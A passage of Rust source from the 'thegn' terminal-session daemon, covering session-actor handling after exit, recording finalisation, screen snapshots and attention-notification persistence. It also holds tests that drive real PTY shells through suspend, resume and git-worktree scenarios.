            RecordSpec::Status => Ok(self.record_status()),
        }
    }

    fn answer_after_exit(&mut self, msg: SessionMsg, final_screen: &EventFrame) {
        match msg {
            // A snapshot queued while the session tore down still answers with
            // the final screen — the frame the tombstone keeps — instead of
            // dropping its reply, which the service reports as not-found (the
            // control-plane spec: a late snapshot answers, never 404s).
            SessionMsg::Snapshot { reply } => {
                if reply.is_closed() {
                    return;
                }
                if reply.send(final_screen.clone()).is_err() {
                    tracing::trace!(
                        target: "thegn::daemon",
                        session = %self.meta.id,
                        "snapshot requester went away after session exit"
                    );
                }
            }
            // An attach that raced the exit gets the conflict a post-exit
            // attach gets from the service, not a dropped reply read as
            // not-found.
            SessionMsg::Attach { reply, .. } => {
                if reply.is_closed() {
                    return;
                }
                let exited = ControlError::Conflict(format!("session {} exited", self.meta.id));
                if reply.send(Err(exited)).is_err() {
                    tracing::trace!(
                        target: "thegn::daemon",
                        session = %self.meta.id,
                        "attach requester went away after session exit"
                    );
                }
            }
            SessionMsg::Record { spec, reply } => {
                let result = match spec {
                    RecordSpec::Start => Err(ControlError::Conflict(format!(
                        "session {} ended; recording not started",
                        self.meta.id
                    ))),
                    RecordSpec::Stop => {
                        self.finalize_recording();
                        Ok(self.record_status())
                    }
                    RecordSpec::Status => Ok(self.record_status()),
                };
                if reply.send(result).is_err() {
                    tracing::debug!(
                        target: "thegn::daemon",
                        session = %self.meta.id,
                        "record reply receiver closed after session exit"
                    );
                }
            }
            SessionMsg::Suspend { reply, .. } | SessionMsg::Resume { reply, .. } => {
                let _ = reply.send(Err(crate::pane_pty::PtyProcessRefusal::Exited));
            }
            _ => {}
        }
    }

    fn drain_mailbox_after_exit(
        &mut self,
        msg_rx: &mut mpsc::Receiver<SessionMsg>,
        final_screen: &EventFrame,
    ) {
        msg_rx.close();
        while let Ok(msg) = msg_rx.try_recv() {
            self.answer_after_exit(msg, final_screen);
        }
    }

    /// Stop admission and detach finalization from the actor. The worker's
    /// bounded wait completes off-runtime and reports back through the mailbox.
    fn finalize_recording(&mut self) {
        if let Some(rec) = self.recorder.take() {
            self.record_stopping = true;
            self.record_capped = rec.capped();
            self.record_truncated = rec.failure();
            self.record_dropped_bytes = rec.dropped_bytes();
            self.record_last_path = Some(rec.path().to_path_buf());
            if let Ok(mut live) = self.live.lock() {
                live.recording = None;
            }
            let _ = self.events.send(Arc::new(EventFrame::Sessions)); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
            if let Some(completed) = self.recording_done_tx.as_ref() {
                rec.finish_background(completed.clone());
            }
        }
    }

    fn finalize_done_recording(&mut self) {
        if self.recorder.as_ref().is_some_and(|rec| rec.done()) {
            self.finalize_recording();
        }
    }

    fn recording_completed(&mut self, fin: super::record::Finished) {
        if fin.generation != self.record_generation {
            if let Some(reason) = &fin.truncated {
                tracing::warn!(
                    target: "thegn::daemon",
                    session = %self.meta.id,
                    generation = fin.generation,
                    current_generation = self.record_generation,
                    path = %fin.path.display(),
                    reason = %reason,
                    "stale recording completion was truncated"
                );
            } else {
                tracing::debug!(
                    target: "thegn::daemon",
                    session = %self.meta.id,
                    generation = fin.generation,
                    current_generation = self.record_generation,
                    path = %fin.path.display(),
                    "ignoring stale recording completion"
                );
            }
            return;
        }
        if self
            .recorder
            .as_ref()
            .is_some_and(|rec| rec.generation() == fin.generation)
        {
            self.recorder.take();
        }
        if fin.late {
            tracing::info!(
                target: "thegn::daemon",
                session = %self.meta.id,
                generation = fin.generation,
                path = %fin.path.display(),
                "late recording completion replaced timeout status"
            );
        }
        self.record_dropped_bytes = self.record_dropped_bytes.max(fin.dropped_bytes);
        self.record_capped = fin.capped;
        if let Some(reason) = &fin.truncated {
            tracing::warn!(
                target: "thegn::daemon",
                session = %self.meta.id,
                path = %fin.path.display(),
                reason = %reason,
                "recording could not be finalized — the .cast file is truncated"
            );
        }
        let awaiting_late_result = !fin.late
            && fin
                .truncated
                .as_deref()
                .is_some_and(|reason| reason == super::record::LATE_TIMEOUT_REASON);
        self.record_truncated = fin.truncated;
        self.record_stopping = awaiting_late_result;
        self.record_last_path = Some(fin.path);
        if let Ok(mut live) = self.live.lock() {
            live.recording = None;
        }
        let _ = self.events.send(Arc::new(EventFrame::Sessions)); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
    }

    /// The current recording state for a `sessions.record` reply — status and
    /// path only, never the recorded contents.
    fn record_status(&mut self) -> RecordStatus {
        self.finalize_done_recording();
        RecordStatus {
            recording: self.recorder.is_some(),
            path: self
                .record_last_path
                .as_ref()
                .map(|p| p.to_string_lossy().into_owned()),
            bytes: self
                .recorder
                .as_ref()
                .map(|r| r.bytes_written())
                .unwrap_or(0),
            capped: self.record_capped,
            truncated: self.record_truncated.clone(),
            dropped_bytes: self
                .recorder
                .as_ref()
                .map_or(self.record_dropped_bytes, |rec| rec.dropped_bytes()),
            stopping: self.record_stopping,
        }
    }

    /// Capture everything worth keeping about a session that is about to end.
    fn build_tombstone(&self, exit_code: Option<i32>) -> Tombstone {
        let len = self.history.len();
        let start = len.saturating_sub(TOMBSTONE_HISTORY_LINES);
        let (rows, cols, attached) = self
            .live
            .lock()
            .map(|l| (l.rows, l.cols, l.attached))
            .unwrap_or((24, 80, 0));
        Tombstone {
            meta: self.meta.clone(),
            exit_code,
            exited_at_ms: now_ms(),
            final_screen: self.snapshot_frame_with(TOMBSTONE_HISTORY_LINES),
            history_tail: (start..len)
                .filter_map(|i| self.history.get(i))
                .map(str::to_string)
                .collect(),
            last_state: self.state(),
            last_output_unix_secs: self.live.lock().ok().and_then(|l| l.last_output_unix_secs),
            // Who was watching at death — the retry observer's scope gate.
            attached,
            rows,
            cols,
            recording: self.record_last_path.clone(),
        }
    }
}

/// Stamp the last-output time into the shared listing row. A plain store under
/// an already-existing mutex: no timer, no wake source.
fn record_last_output(live: &Mutex<LiveMeta>, at: i64) {
    if let Ok(mut live) = live.lock() {
        live.last_output_unix_secs = Some(at);
    }
}

fn earlier_deadline(
    current: Option<tokio::time::Instant>,
    refreshed: Option<tokio::time::Instant>,
) -> Option<tokio::time::Instant> {
    match (current, refreshed) {
        (Some(current), Some(refreshed)) => Some(current.min(refreshed)),
        (Some(current), None) => Some(current),
        (None, refreshed) => refreshed,
    }
}

fn now_unix_secs_i64() -> i64 {
    now_ms() / 1000
}

/// Sleep until `at`, or forever when there is nothing to wait for.
///
/// `pending()` is what makes "a settled session arms no timer" literal: the
/// `select!` arm is simply never ready, so it costs one parked future and no
/// wakeups at all.
async fn sleep_until_opt(at: Option<tokio::time::Instant>) {
    match at {
        Some(t) => tokio::time::sleep_until(t).await,
        None => std::future::pending::<()>().await,
    }
}

async fn notified_opt(wake: Option<&tokio::sync::Notify>) {
    match wake {
        Some(wake) => wake.notified().await,
        None => std::future::pending::<()>().await,
    }
}

fn unix_now_secs() -> f64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs_f64())
        .unwrap_or(0.0)
}

fn now_ms() -> i64 {
    thegn_core::util::now_ms()
}

/// Apply the live-error state machine to the newly completed history lines.
/// Lines are processed in order because one PTY read can contain both a
/// harness banner and the normal output that resumes the agent.
fn classify_error_history(
    state: &mut AgentErrorState,
    signatures: &AgentErrorSignatures,
    history: &HistoryBuffer,
    pushed_before: u64,
) {
    let pushed = history.total_pushed().saturating_sub(pushed_before);
    let len = history.len();
    let start = len.saturating_sub(pushed as usize);
    for i in start..len {
        if let Some(line) = history.get(i) {
            if thegn_core::agent_error::classify_error_line(line, signatures).is_some() {
                state.note_error(line);
            } else {
                state.clear_on_resume();
            }
        }
    }
}

/// Whether a session's launched program can be an agent, by the same rules the
/// sidebar applies: a recognized `[activity] agent_programs` program or a
/// configured `[[agents]]` command. Entry names are handled by the explicit
/// launch identity carried in `SessionMeta`, so a raw command cannot collide
/// with an unrelated agent alias.
pub(crate) fn is_agent_program(program: &str, cfg: &Config) -> bool {
    if program.is_empty() || cfg.tool_command(program).is_some() {
        return false;
    }
    cfg.activity.is_agent_program(program)
        || cfg
            .agents
            .iter()
            .any(|a| crate::pane::agent_program_name(&a.command, &a.name) == program)
}

pub(crate) fn state_str(s: PaneAgentState) -> &'static str {
    match s {
        PaneAgentState::Blocked => "blocked",
        PaneAgentState::Working => "working",
        PaneAgentState::Done => "done",
        PaneAgentState::Idle => "idle",
    }
}

fn activity_str(k: thegn_core::attention::ActivityKind) -> &'static str {
    use thegn_core::attention::ActivityKind as A;
    match k {
        A::None => "none",
        A::Active => "active",
        A::Loading => "loading",
        A::Waiting => "waiting",
        A::Read => "read",
    }
}

fn snap_color(c: CellColor) -> SnapColor {
    match c {
        CellColor::Default => SnapColor::Default,
        CellColor::Indexed(n) => SnapColor::Indexed(n),
        CellColor::Rgb(r, g, b) => SnapColor::Rgb(r, g, b),
    }
}

/// Lower the emulator grid + history tail into the pure snapshot model
/// (`thegn_core::term_snapshot`). The daemon's emulator is never scrolled,
/// so `cell()` reads the live screen.
pub(crate) fn snapshot_of(
    emu: &dyn PaneEmulator,
    history: &HistoryBuffer,
    history_lines: usize,
    seq: u64,
    modify_other_keys: u8,
) -> ScreenSnapshot {
    let (rows, cols) = emu.size();
    let alt_screen = emu.alt_screen();
    let mut cells = Vec::with_capacity(rows as usize * cols as usize);
    for row in 0..rows {
        for col in 0..cols {
            let cell = emu.cell(row, col).unwrap_or_default();
            let wide = unicode_width::UnicodeWidthStr::width(cell.text.as_str()) >= 2;
            cells.push(SnapCell {
                text: cell.text,
                fg: snap_color(cell.fg),
                bg: snap_color(cell.bg),
                bold: cell.bold,
                italic: cell.italic,
                underline: cell.underline,
                inverse: cell.inverse,
                wide,
            });
        }
    }
    let history_tail = if alt_screen {
        String::new()
    } else if let Some(lines) = emu.scrollback_text(history_lines, false) {
        lines.join("\n")
    } else {
        let total = history.len();
        let start = total.saturating_sub(history_lines);
        let mut lines: Vec<&str> = (start..total).filter_map(|i| history.get(i)).collect();
        while lines.last().is_some_and(|l| l.trim().is_empty()) {
            lines.pop();
        }
        lines.join("\n")
    };
    let (mouse_mode, sgr_mouse) = emu.mouse_mode();
    let mouse = match mouse_mode {
        MouseMode::None => 0,
        MouseMode::Press => 9,
        MouseMode::PressRelease => 1000,
        MouseMode::ButtonMotion => 1002,
        MouseMode::AnyMotion => 1003,
    };
    ScreenSnapshot {
        rows,
        cols,
        cursor: emu.cursor(),
        // The emulator trait doesn't expose cursor visibility (a rare, transient
        // state); default to visible — the client's own emulator corrects it
        // from the very next live delta if the app had hidden it.
        cursor_visible: true,
        alt_screen,
        app_cursor: emu.application_cursor(),
        bracketed_paste: emu.bracketed_paste(),
        modify_other_keys,
        kitty_keyboard_flags: emu.kitty_flags().bits(),
        mouse,
        sgr_mouse,
        utf8_mouse: emu.utf8_mouse(),
        focus_reporting: emu.focus_reporting(),
        application_keypad: emu.application_keypad(),
        alternate_scroll: emu.alternate_scroll(),
        title: emu.title().unwrap_or_default(),
        history_tail,
        cells,
        seq,
    }
}

/// One raised hand's persistence job, built on the actor loop and run on a
/// blocking thread by `persist_attention`.
struct AttentionWrite {
    session: String,
    worktree: String,
    title: String,
    body: String,
    /// The audit row's message (`title — body`, or the body alone).
    message: String,
    /// `[notifications] agent_attention_inbox`.
    inbox_row: bool,
    /// The session's attention generation claimed by this raise.
    gen_at_raise: u64,
    /// The session's raise sequence claimed by this raise.
    raise_seq: u64,
}

/// Persist a raised hand: the `session_attention` state row, and (opt-in) the
/// session's single current audit row. Runs under the daemon DB lock, so the
/// stamp checks below are ordered against every other attention write.
fn persist_attention(
    db: &thegn_core::db::Db,
    w: &AttentionWrite,
    attention_gen: &std::sync::atomic::AtomicU64,
    raise_seq: &std::sync::atomic::AtomicU64,
) {
    use std::sync::atomic::Ordering::SeqCst;
    use thegn_core::store::NotificationStore;
    let row = thegn_core::osc_attention::SessionAttention {
        session: w.session.clone(),
        worktree_path: w.worktree.clone(),
        title: w.title.clone(),
        body: w.body.clone(),
        since: thegn_core::util::now(),
    };
    // Skip the state write if the hand has already come down (the user
    // answered, or the session ended) while this task queued: raising it now
    // would outlive the answer with nothing left to lower it.
    if attention_gen.load(SeqCst) == w.gen_at_raise
        && let Err(e) = db.put_session_attention(&row)
    {
        tracing::warn!(target: "thegn::daemon", "attention state write failed: {e}");
    }
    // Opt-in audit trail (`[notifications] agent_attention_inbox`, off by
    // default). Delete-then-insert per session, so the inbox holds the CURRENT
    // hand rather than one row per agent turn. This path deliberately bypasses
    // `notify::record`: the daemon may be a separate process with no
    // `NotifyState` to route through.
    //
    // An answer does not suppress it — the agent DID ask, and the trail
    // records the ask — but a LATER raise does: if a newer signal has been
    // stamped, its own task owns the current row, and writing this older
    // message (perhaps after the newer task already ran) would leave the
    // stale ask as the session's only row (THE-3427).
    if !w.inbox_row || raise_seq.load(SeqCst) != w.raise_seq {
        return;
    }
    // Retire this session's previous hand through the existing per-row
    // `delete_notification` rather than growing the trait. It must DELETE, not
    // mark read: the inbox lists read rows too (`get_all_notifications`), so
    // merely marking them read would still leave one row per agent turn in
    // the list — the very pile THE-68 is about, just greyed. For the same
    // reason the sweep is over ALL rows, not just unread ones: a superseded
    // row the user had already marked read (per-row `x`, or `a`) is still IN
    // the list, so scanning only the unread set would let the pile grow one
    // row per turn again after any clear.
    let stale = db.get_all_notifications(usize::MAX).unwrap_or_default();
    for n in stale.iter().filter(|n| {
        n.kind == thegn_core::notification::NotificationKind::AgentAttention
            && n.source_ref == w.session
    }) {
        if let Err(e) = db.delete_notification(n.id) {
            tracing::warn!(target: "thegn::daemon", "attention row retire failed: {e}");
        }
    }
    if let Err(e) =
        crate::automation_events::emit(db, "agent_attention", &w.session, &w.message, &w.worktree)
    {
        tracing::warn!(target: "thegn::daemon", "attention notification failed: {e}");
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use thegn_core::control_wire::EventFrame;
    use thegn_core::history::feed_bytes_to_history;

    #[test]
    fn sequenced_input_deduplicates_per_principal_and_client() {
        let mut sequences = HashMap::new();
        assert_eq!(
            record_input_sequence(&mut sequences, "p1", "c1", 1),
            (true, 1)
        );
        assert_eq!(
            record_input_sequence(&mut sequences, "p1", "c1", 1),
            (false, 1)
        );
        assert_eq!(
            record_input_sequence(&mut sequences, "p1", "c1", 3),
            (true, 3)
        );
        assert_eq!(
            record_input_sequence(&mut sequences, "p1", "c1", 2),
            (false, 3)
        );
        assert_eq!(
            record_input_sequence(&mut sequences, "p2", "c1", 1),
            (true, 1)
        );
        assert_eq!(
            record_input_sequence(&mut sequences, "p1", "c2", 1),
            (true, 1)
        );
    }

    #[test]
    fn sequenced_input_never_reorders_and_a_gap_applies_forward() {
        let mut sequences = HashMap::new();
        // 4 was refused by a full PTY queue and never typed; 5 arrives next.
        assert_eq!(
            record_input_sequence(&mut sequences, "p", "c", 3),
            (true, 3)
        );
        assert_eq!(
            record_input_sequence(&mut sequences, "p", "c", 5),
            (true, 5)
        );
        // A late resend of 4 is below the mark: acknowledged, never typed, so
        // it cannot land after 5.
        assert_eq!(
            record_input_sequence(&mut sequences, "p", "c", 4),
            (false, 5)
        );
    }

    #[test]
    fn sequenced_input_marks_are_bounded_and_forget_the_least_recent() {
        let mut sequences = HashMap::new();
        for n in 0..(MAX_INPUT_SEQUENCE_CLIENTS + 10) {
            let client = format!("c{n}");
            assert!(record_input_sequence(&mut sequences, "p", &client, 1).0);
        }
        assert_eq!(sequences.len(), MAX_INPUT_SEQUENCE_CLIENTS);
        assert!(!sequences.contains_key(&("p".to_owned(), "c0".to_owned())));
        let newest = format!("c{}", MAX_INPUT_SEQUENCE_CLIENTS + 9);
        assert!(sequences.contains_key(&("p".to_owned(), newest)));
        // A client that keeps typing is never the one evicted.
        assert!(record_input_sequence(&mut sequences, "p", "c10", 2).0);
        for n in 0..(MAX_INPUT_SEQUENCE_CLIENTS - 1) {
            record_input_sequence(&mut sequences, "q", &format!("d{n}"), 1);
        }
        assert!(sequences.contains_key(&("p".to_owned(), "c10".to_owned())));
        assert_eq!(sequences.len(), MAX_INPUT_SEQUENCE_CLIENTS);
    }

    fn meta_running(id: &str, program: &str) -> SessionMeta {
        SessionMeta {
            id: id.into(),
            worktree: Some("/wt/a".into()),
            program: program.into(),
            agent_launch: false,
            cwd: None,
            created_at_ms: 0,
            pid: None,
            forked_from: None,
            parent_session: None,
        }
    }

    struct Harness {
        msg_tx: mpsc::Sender<SessionMsg>,
        pane_tx: mpsc::Sender<PaneEvent>,
        live: Arc<Mutex<LiveMeta>>,
        idle_rx: mpsc::UnboundedReceiver<IdleTransition>,
        tombs: Arc<tokio::sync::Mutex<Graveyard<Tombstone>>>,
        /// A receiver subscribed BEFORE the actor is spawned. `open_pty` starts
        /// the child immediately, so its first output — an `OSC 9`, or a fast
        /// `exit` — is already queued when `actor.run` is spawned: a test that
        /// subscribes on the line after `spawn_actor*` returns can be
        /// descheduled just long enough for the actor to publish the very frame
        /// it is about to wait for, and `broadcast` delivers nothing sent before
        /// a subscribe. Use this instead of `events.subscribe()` for any frame a
        /// session can emit on its own.
        feed: broadcast::Receiver<Arc<EventFrame>>,
        db: super::super::service::SharedDb,
    }

    struct BuiltActor {
        actor: SessionActor,
        pane_rx: mpsc::Receiver<PaneEvent>,
        msg_rx: mpsc::Receiver<SessionMsg>,
        harness: Harness,
    }

    /// Spawn a real PTY session actor running `script` under `/bin/sh -c`.
    fn spawn_actor(script: &str, sub_cap: Option<usize>) -> Harness {
        spawn_actor_as(script, sub_cap, "sh")
    }

    /// As [`spawn_actor`], with an explicit launched program — `"claude"` makes
    /// the session agent-bearing, which is what the activity projection gates on.
    fn spawn_actor_as(script: &str, sub_cap: Option<usize>, program: &str) -> Harness {
        spawn_actor_cfg(script, sub_cap, program, Config::default())
    }

    /// As [`spawn_actor_as`], with an explicit config — the OSC attention path
    /// branches on `[notifications] agent_attention_inbox`.
    fn spawn_actor_cfg(
        script: &str,
        sub_cap: Option<usize>,
        program: &str,
        cfg: Config,
    ) -> Harness {
        let BuiltActor {
            actor,
            pane_rx,
            msg_rx,
            harness,
        } = build_actor_cfg(script, sub_cap, program, cfg);
        tokio::spawn(actor.run(pane_rx, msg_rx));
        harness
    }

    /// A Git command typed into the pane is an event source independent of
    /// daemon verbs and the control API. The registered linked worktree must be
    /// refreshed through the PTY output and Git metadata watcher routes.
    #[tokio::test(flavor = "multi_thread")]
    #[expect(clippy::disallowed_methods, reason = "isolated live-pane Git fixture")]
    async fn a_live_pane_checkout_pokes_the_registered_linked_worktree() {
        use super::super::git_facts_watch::{GitFactsWatch, OnChange};
        use std::collections::HashSet;
        use std::sync::{Arc, Mutex as StdMutex};
        use std::time::{Duration, Instant};

        let tmp = tempfile::tempdir().expect("isolated Git fixture");
        let main = tmp.path().join("main");
        std::fs::create_dir_all(&main).expect("main checkout directory");
        for args in [
            vec!["init", "-q", "-b", "main"],
            vec![
                "-c",
                "commit.gpgsign=false",
                "-c",
                "user.name=thegn",
                "-c",
                "user.email=thegn@example.invalid",
                "commit",
                "-q",
                "--allow-empty",
                "-m",
                "init",
            ],
        ] {
            let output = thegn_core::util::git_cmd(&main)
                .args(&args)
                .output()
                .expect("fixture Git command starts");
            assert!(
                output.status.success(),
                "git {args:?}: {}",
                String::from_utf8_lossy(&output.stderr)
            );
        }
        let linked = tmp.path().join("linked");
        let output = thegn_core::util::git_cmd(&main)
            .args([
                "worktree",
                "add",
                "-q",
                "-b",
                "feature",
                linked.to_str().unwrap(),
            ])
            .output()
            .expect("linked-worktree fixture starts");
        assert!(
            output.status.success(),
            "git worktree add: {}",
            String::from_utf8_lossy(&output.stderr)
        );

        let key = linked.to_string_lossy().into_owned();
        let seen = Arc::new(StdMutex::new(Vec::new()));
        let sink = seen.clone();
        let on_change: OnChange = Arc::new(move |path| {
            sink.lock().expect("change collector").push(path.to_owned());
        });
        let watch = GitFactsWatch::new();
        watch.reconcile(HashSet::from([key.clone()]), || on_change);
        watch.wait_for_registration();
        tokio::time::sleep(Duration::from_millis(300)).await;
        assert!(
            seen.lock().expect("change collector").is_empty(),
            "subscribed idle produces no refresh event"
        );

        let linked_script_path = linked.to_string_lossy().replace('\'', "'\\''");
        // The pane stays live (`exec cat`, like every other actor test) until the
        // explicit Kill below: a pane that ends on its own after a fixed sleep
        // closes the mailbox, and the teardown `send` raced that exit.
        let script = format!(
            "printf 'pane-checkout-started\\n'; git -C '{linked_script_path}' checkout -q -b pane-checkout; exec cat"
        );
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            harness,
        } = build_actor_cfg(&script, None, "sh", Config::default());
        actor.meta.worktree = Some(key.clone());
        let mut feed = harness.feed;
        tokio::spawn(actor.run(pane_rx, msg_rx));

        tokio::time::timeout(Duration::from_secs(15), async {
            loop {
                if seen
                    .lock()
                    .expect("change collector")
                    .iter()
                    .any(|path| path == &key)
                {
                    break;
                }
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
        })
        .await
        .expect("the live-pane checkout pokes its registered linked worktree");
        let output = thegn_core::util::git_cmd(&linked)
            .args(["branch", "--show-current"])
            .output()
            .expect("read linked checkout branch");
        assert!(output.status.success());
        assert_eq!(
            String::from_utf8_lossy(&output.stdout).trim(),
            "pane-checkout"
        );

        watch.reconcile(HashSet::new(), || unreachable!("last subscriber left"));
        let deadline = Instant::now() + Duration::from_secs(5);
        while watch.thread_alive() && Instant::now() < deadline {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        assert!(
            !watch.thread_alive(),
            "the final unsubscribe releases watcher interest"
        );

        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("live pane accepts teardown");
        tokio::time::timeout(Duration::from_secs(5), async {
            loop {
                if matches!(feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("live pane actor tears down");
    }

    fn build_actor_cfg(
        script: &str,
        sub_cap: Option<usize>,
        program: &str,
        cfg: Config,
    ) -> BuiltActor {
        build_actor_argv(
            &["/bin/sh".into(), "-c".into(), script.into()],
            sub_cap,
            program,
            cfg,
        )
    }

    /// Like `build_actor_cfg`, but the PTY runs `argv` directly, so a test can
    /// launch a non-shell transport.
    fn build_actor_argv(
        argv: &[String],
        sub_cap: Option<usize>,
        program: &str,
        cfg: Config,
    ) -> BuiltActor {
        let (pane_tx, pane_rx) = mpsc::channel(256);
        let pty = crate::pane_pty::open_pty(
            0,
            argv,
            None,
            &[],
            24,
            80,
            pane_tx.clone(),
            None,
            None, // no grid in the daemon — no off-thread feed sink
            None,
        )
        .expect("open pty");
        let (events, _keep) = broadcast::channel(64);
        std::mem::forget(_keep); // keep the feed open for the actor's lifetime
        let (idle_tx, idle_rx) = mpsc::unbounded_channel();
        let tombs = Arc::new(tokio::sync::Mutex::new(Graveyard::new(
            super::super::tombstone::MAX_TOMBSTONES,
            super::super::tombstone::TOMBSTONE_TTL_MS,
        )));
        let db = Arc::new(Mutex::new(
            thegn_core::db::Db::open_memory().expect("in-memory db"),
        ));
        let sessions = Arc::new(tokio::sync::Mutex::new(HashMap::new()));
        let live = Arc::new(Mutex::new(LiveMeta {
            rows: 24,
            cols: 80,
            attached: 0,
            ..Default::default()
        }));
        let mut actor = SessionActor::new(
            meta_running("s1", program),
            live.clone(),
            pty,
            24,
            80,
            events.clone(),
            idle_tx,
            sessions,
            tombs.clone(),
            db.clone(),
            Arc::new(cfg),
            None,
            "test-daemon".into(),
        );
        if let Some(cap) = sub_cap {
            actor.set_sub_cap(cap);
        }
        let (msg_tx, msg_rx) = mpsc::channel(16);
        // Subscribe BEFORE the actor can publish anything — see `Harness::feed`.
        let feed = events.subscribe();
        BuiltActor {
            actor,
            pane_rx,
            msg_rx,
            harness: Harness {
                msg_tx,
                pane_tx,
                live,
                idle_rx,
                tombs,
                feed,
                db,
            },
        }
    }

    #[test]
    fn actor_initializes_live_agent_state() {
        let built = build_actor_cfg("cat", None, "claude", Config::default());
        let live = built.harness.live.lock().unwrap();
        assert!(live.agent);
        assert_eq!(live.agent_state, Some(PaneAgentState::Idle));
    }

    #[tokio::test]
    async fn actor_mailbox_suspend_resume_preserves_live_shell_and_rejects_stale_identity() {
        if !cfg!(target_os = "linux") {
            return;
        }
        let mut built = build_actor_cfg(
            "printf 'shell-sentinel\\n'; while :; do sleep 1; done",
            None,
            "sh",
            Config::default(),
        );
        let pid = built.actor.pty.pid.expect("test shell pid");
        built.actor.meta.pid = Some(pid);
        let session_id = built.actor.meta.id.clone();
        let h = built.harness;
        tokio::spawn(built.actor.run(built.pane_rx, built.msg_rx));

        let tail = async {
            loop {
                let (reply, result) = oneshot::channel();
                h.msg_tx
                    .send(SessionMsg::HistoryTail { reply })
                    .await
                    .expect("history request");
                if result
                    .await
                    .expect("history reply")
                    .contains("shell-sentinel")
                {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
        };
        tokio::time::timeout(std::time::Duration::from_secs(3), tail)
            .await
            .expect("shell sentinel should reach actor history");

        assert_eq!(
            suspend_session(&h.msg_tx, "stale-session".into(), pid).await,
            Err(crate::pane_pty::PtyProcessRefusal::StaleIdentity)
        );
        assert_eq!(
            suspend_session(&h.msg_tx, "s1".into(), pid.saturating_add(1)).await,
            Err(crate::pane_pty::PtyProcessRefusal::StaleIdentity)
        );
        suspend_session(&h.msg_tx, "s1".into(), pid)
            .await
            .expect("suspend live shell");
        resume_session(&h.msg_tx, "s1".into(), pid)
            .await
            .expect("resume same shell");
        let (reply, result) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::HistoryTail { reply })
            .await
            .expect("history request");
        assert!(
            result
                .await
                .expect("history reply")
                .contains("shell-sentinel")
        );
        assert_eq!(session_id, "s1");
        let _ = h.msg_tx.send(SessionMsg::Kill).await;
    }

    #[tokio::test]
    async fn actor_mailbox_reports_exit_during_suspend_signal() {
        if !cfg!(target_os = "linux") {
            return;
        }
        let mut built = build_actor_cfg("while :; do sleep 1; done", None, "sh", Config::default());
        let pid = built.actor.pty.pid.expect("test shell pid");
        built.actor.meta.pid = Some(pid);
        built.actor.pty.process.set_before_signal_hook(move || {
            assert!(
                crate::platform::kill_test_child(pid),
                "kill shell at the suspend signal boundary"
            );
        });
        let h = built.harness;
        tokio::spawn(built.actor.run(built.pane_rx, built.msg_rx));
        assert_eq!(
            suspend_session(&h.msg_tx, "s1".into(), pid).await,
            Err(crate::pane_pty::PtyProcessRefusal::Exited)
        );
    }

    #[tokio::test]
    async fn actor_mailbox_refuses_unsupported_transport_without_signaling_live_pid() {
        // `sleep` launched directly is not a local shell, so its PTY carries no
        // owned process group: a wrapper-like transport (hibernation spec).
        let mut built = build_actor_argv(
            &["sleep".into(), "10".into()],
            None,
            "sleep",
            Config::default(),
        );
        let pid = built.actor.pty.pid.expect("test launcher pid");
        built.actor.meta.pid = Some(pid);
        let process = built.actor.pty.process.clone();
        let h = built.harness;
        tokio::spawn(built.actor.run(built.pane_rx, built.msg_rx));

        assert_eq!(
            suspend_session(&h.msg_tx, "s1".into(), pid).await,
            Err(crate::pane_pty::PtyProcessRefusal::UnsupportedTransport)
        );
        assert!(!process.child_exited(), "unsupported launcher was signaled");
        let _ = h.msg_tx.send(SessionMsg::Kill).await;
    }

    #[test]
    fn configured_agent_alias_alone_does_not_classify_a_raw_program() {
        let cfg = Config {
            agents: vec![thegn_core::config::NamedCommand {
                name: "claude-opus".into(),
                command: "claude --model opus".into(),
                backends: Vec::new(),
                failover: Default::default(),
                params: Default::default(),
                hints: Vec::new(),
                provider: None,
                harness: None,
                model: None,
                env: Default::default(),
                permissions: Vec::new(),
                resume: false,
                route_via_proxy: false,
                drawer_scope: None,
                drawer_cwd: None,
            }],
            ..Config::default()
        };
        let built = build_actor_cfg("cat", None, "claude-opus", cfg);
        let live = built.harness.live.lock().unwrap();
        assert!(!live.agent);
        assert_eq!(live.agent_state, None);
    }

    #[test]
    fn daemon_snapshots_keep_modify_other_keys_levels_per_pane() {
        let BuiltActor {
            actor: mut first, ..
        } = build_actor_cfg("cat", None, "sh", Config::default());
        let BuiltActor {
            actor: mut second, ..
        } = build_actor_cfg("cat", None, "sh", Config::default());

        first.on_output(b"\x1b[>4;");
        let (partial_seq, partial) = snapshot_parts(&first.snapshot_frame(false));
        assert_eq!(partial_seq, 1);
        assert!(partial.contains("\x1b[>4;0m"));
        assert!(partial.contains("\x1b[=0;1u"));

        first.on_output(b"1m\x1b[>5u");
        second.on_output(b"\x1b[>4;2m");
        let (first_seq, first_snapshot) = snapshot_parts(&first.snapshot_frame(false));
        let (second_seq, second_snapshot) = snapshot_parts(&second.snapshot_frame(false));
        assert_eq!(first_seq, 2);
        assert_eq!(second_seq, 1);
        assert!(first_snapshot.contains("\x1b[>4;1m"));
        assert!(first_snapshot.contains("\x1b[=5;1u"));
        assert!(second_snapshot.contains("\x1b[>4;2m"));
        assert!(second_snapshot.contains("\x1b[=0;1u"));
    }

    #[test]
    fn daemon_snapshot_keeps_screen_and_keyboard_mode_at_applied_boundary() {
        let BuiltActor { mut actor, .. } = build_actor_cfg("cat", None, "sh", Config::default());

        actor.on_output(b"\x1b[?2026hnew\x1b[>4;2m");
        let (before_seq, before) = snapshot_parts(&actor.snapshot_frame(false));
        assert_eq!(before_seq, 1);
        assert!(
            !before.contains("new"),
            "synchronized text is not applied yet"
        );
        assert!(before.contains("\x1b[>4;0m"));

        actor.on_output(b"\x1b[?2026l");
        let (after_seq, after) = snapshot_parts(&actor.snapshot_frame(false));
        assert_eq!(after_seq, 2);
        assert!(
            after.contains("new"),
            "text is applied when synchronization ends"
        );
        assert!(after.contains("\x1b[>4;2m"));
    }

    /// `on_resize` clamps a geometry past the shared bound instead of letting
    /// the emulator allocate it.
    #[tokio::test]
